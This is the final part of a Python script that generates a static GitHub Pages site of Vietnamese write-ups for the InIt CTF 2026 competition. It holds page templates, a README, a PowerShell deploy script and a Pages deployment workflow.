    <span>{esc(ch['title'])}</span>
  </nav>
  <header class="article-head">
    <div class="eyebrow"><span class="cat cat-{cat['hue']}">{cat['name']}</span></div>
    <h1>{esc(ch['title'])}</h1>
    <div class="article-meta">
      <span><b>{ch['pts']}</b> điểm</span><span class="sep">·</span>
      {meta_solves}
      <span>Tác giả <b>{esc(ch['author'])}</b></span>
    </div>
  </header>
  <div class="article-body">
    {''.join(parts)}
    <nav class="pager" aria-label="Điều hướng bài">
      {prev_html}
      {next_html}
    </nav>
  </div>
</div>
"""
    return shell(
        title=f"{ch['title']} — InIt CTF 2026",
        description=ch["oneliner"],
        body=body,
        rel="../",
        active=cat["name"],
    )


def build_files_page() -> str:
    rows = []
    for ch in CHALLENGES:
        cat = CATS[ch["cat"]]
        for f in ch.get("files", []):
            size, digest = file_info(f["file"])
            rows.append(f"""<tr>
  <td><a class="fname" href="{href('assets/files/' + f['file'])}" download>{esc(f['display'])}</a></td>
  <td><span class="fcat">{cat['name']}</span></td>
  <td><a href="challenges/{ch['slug']}.html">{esc(ch['title'])}</a></td>
  <td class="num">{human_size(size)}</td>
  <td class="hash" title="{digest}">{digest[:16]}…</td>
</tr>""")
    body = f"""
<div class="wrap">
  <nav class="breadcrumb" aria-label="Breadcrumb">
    <a href="index.html">Tổng quan</a><span class="sep">/</span><span>Kho file</span>
  </nav>
  <header class="article-head">
    <div class="eyebrow"><span class="dot"></span>Handout gốc · {len(rows)} file</div>
    <h1>Kho file</h1>
    <p class="hero-lede" style="margin-top:16px">Toàn bộ file đề còn giữ được, tải trực tiếp từ đây. Không có file nào bị chỉnh sửa nội dung; hash SHA-256 chỉ để kiểm tra sau khi tải.</p>
  </header>
  <section class="article-body">
    <div class="warn">
      <b>Lưu ý khi mở:</b> archive <code>2026-india-trip.7z</code> dùng mật khẩu <code>camera-found</code>. Hai handout <code>ledgerlite_handout.zip</code> và <code>cashnow_handout.zip</code> chứa source + <code>docker-compose.yml</code> để chạy lại challenge web khi server giải đã tắt. Riêng <code>careless.zip</code> (The Careless Twins) không có trong bộ lưu gốc.
    </div>
    <div class="table-wrap">
      <table>
        <thead><tr><th>File</th><th>Mảng</th><th>Challenge</th><th class="num">Dung lượng</th><th>SHA-256</th></tr></thead>
        <tbody>
          {''.join(rows)}
        </tbody>
      </table>
    </div>
  </section>
</div>
"""
    return shell(
        title="Kho file — InIt CTF 2026",
        description="Tải toàn bộ handout của InIt CTF 2026 kèm hash SHA-256.",
        body=body,
        active="Kho file",
    )


def build_404() -> str:
    body = """
<div class="wrap">
  <header class="article-head" style="border-bottom:0">
    <div class="eyebrow"><span class="dot"></span>404</div>
    <h1>Trang này không tồn tại.</h1>
    <p class="hero-lede">Có thể đường dẫn bị gõ sai, hoặc bài đó chưa được viết. Quay về mục lục để chọn lại.</p>
    <p style="margin-top:24px"><a href="index.html" style="font-family:var(--mono);font-size:12px;letter-spacing:.1em;text-transform:uppercase;border:1px solid var(--line-strong);padding:10px 14px;border-radius:3px;text-decoration:none">← Về mục lục</a></p>
  </header>
</div>
"""
    return shell(
        title="404 — InIt CTF 2026",
        description="Không tìm thấy trang.",
        body=body,
    )


# ---------------------------------------------------------------------------
# Repo scaffolding
# ---------------------------------------------------------------------------

README = """# InIt CTF 2026 — writeups

Website tĩnh ghi lại 26 challenge của **InIt CTF 2026** (OSINT · Crypto · Forensics · Misc · Web), kèm toàn bộ file đề tải được.

## Cấu trúc

```
index.html                 # mục lục + tìm kiếm/lọc
categories/<mảng>.html     # 5 trang mảng
challenges/<slug>.html     # 26 trang write-up
files.html                 # kho handout
assets/css, assets/js      # design system + tương tác
assets/files               # handout gốc (96 MB)
tools/build_site.py        # generator: sửa nội dung rồi build lại
```

## Chạy thử local

Mở `index.html` trực tiếp bằng trình duyệt là đủ. Nếu muốn mô phỏng GitHub Pages:

```bash
python -m http.server 8000
# http://localhost:8000
```

## Đưa lên GitHub Pages

Repo đã sẵn sàng, chỉ cần tạo remote và push:

```powershell
git init
git add .
git commit -m "InIt CTF 2026 writeups"
git branch -M main
git remote add origin https://github.com/<username>/init-ctf-2026-writeups.git
git push -u origin main
```

Sau đó vào **Settings → Pages → Build and deployment → Source: GitHub Actions**.
Workflow `.github/workflows/pages.yml` sẽ tự deploy mỗi lần push lên `main`.
Site có dạng `https://<username>.github.io/init-ctf-2026-writeups/`.

> Mọi đường dẫn trong site là tương đối, nên chạy được cả ở gốc domain lẫn trong subpath của project page.

## Sửa nội dung

Sửa `CHALLENGES` trong `tools/build_site.py`, rồi:

```bash
python tools/build_site.py
```

Generator ghi lại toàn bộ HTML, tự tính dung lượng và SHA-256 cho file trong `assets/files`.

## Ghi chú

- Flag giữ nguyên như hệ thống chấm đã nhận.
- Riêng *The Ink That Bled* dùng lời giải đã kiểm chứng trực tiếp (`InIt{u_5h0uLd_h3ar_Taba_ch4k3}`).
- Server web của giải đã tắt; phần Web hướng dẫn chạy lại bằng handout local.
- `careless.zip` của challenge *The Careless Twins* không có trong bộ file gốc.
"""

DEPLOY = """# Push repo này lên GitHub rồi bật Pages.
# Chạy trong PowerShell tại thư mục project: .\\deploy.ps1 -Remote https://github.com/<username>/<repo>.git

param(
  [Parameter(Mandatory = $true)][string]$Remote,
  [string]$Message = "InIt CTF 2026 writeups"
)

if (-not (Test-Path ".git")) { git init }

git add .
git commit -m $Message
git branch -M main

$existing = git remote 2>$null
if ($existing -contains "origin") { git remote set-url origin $Remote } else { git remote add origin $Remote }

git push -u origin main

Write-Host ""
Write-Host "Xong. Vào Settings -> Pages -> Source: GitHub Actions de bat site." -ForegroundColor Green
"""

WORKFLOW = """name: Deploy to GitHub Pages

on:
  push:
    branches: [main]
  workflow_dispatch:

permissions:
  contents: read
  pages: write
  id-token: write

concurrency:
  group: pages
  cancel-in-progress: true

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment:
      name: github-pages
      url: ${{ steps.deployment.outputs.page_url }}
    steps:
      - uses: actions/checkout@v4
      - uses: actions/configure-pages@v5
      - uses: actions/upload-pages-artifact@v3
        with:
          path: .
      - id: deployment
        uses: actions/deploy-pages@v4
"""


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    (ROOT / "index.html").write_text(build_index(), encoding="utf-8")

    cat_dir = ROOT / "categories"
    cat_dir.mkdir(exist_ok=True)
    for key in CAT_ORDER:
        (cat_dir / f"{key}.html").write_text(build_category(key), encoding="utf-8")

    ch_dir = ROOT / "challenges"
    ch_dir.mkdir(exist_ok=True)
    for ch in CHALLENGES:
        (ch_dir / f"{ch['slug']}.html").write_text(build_challenge(ch), encoding="utf-8")

    (ROOT / "files.html").write_text(build_files_page(), encoding="utf-8")
    (ROOT / "404.html").write_text(build_404(), encoding="utf-8")

    (ROOT / ".nojekyll").write_text("", encoding="utf-8")
    (ROOT / "README.md").write_text(README, encoding="utf-8")
    (ROOT / "deploy.ps1").write_text(DEPLOY, encoding="utf-8")
    (ROOT / ".gitignore").write_text(
        "node_modules/\n.DS_Store\nThumbs.db\n*.log\n.od-frames/\n.file-versions/\n.od-skills/\n",
        encoding="utf-8",
    )

    wf_dir = ROOT / ".github" / "workflows"
    wf_dir.mkdir(parents=True, exist_ok=True)
    (wf_dir / "pages.yml").write_text(WORKFLOW, encoding="utf-8")

    print(f"Built {len(CHALLENGES)} challenge pages, 5 category pages, index, files, 404.")


if __name__ == "__main__":
    main()
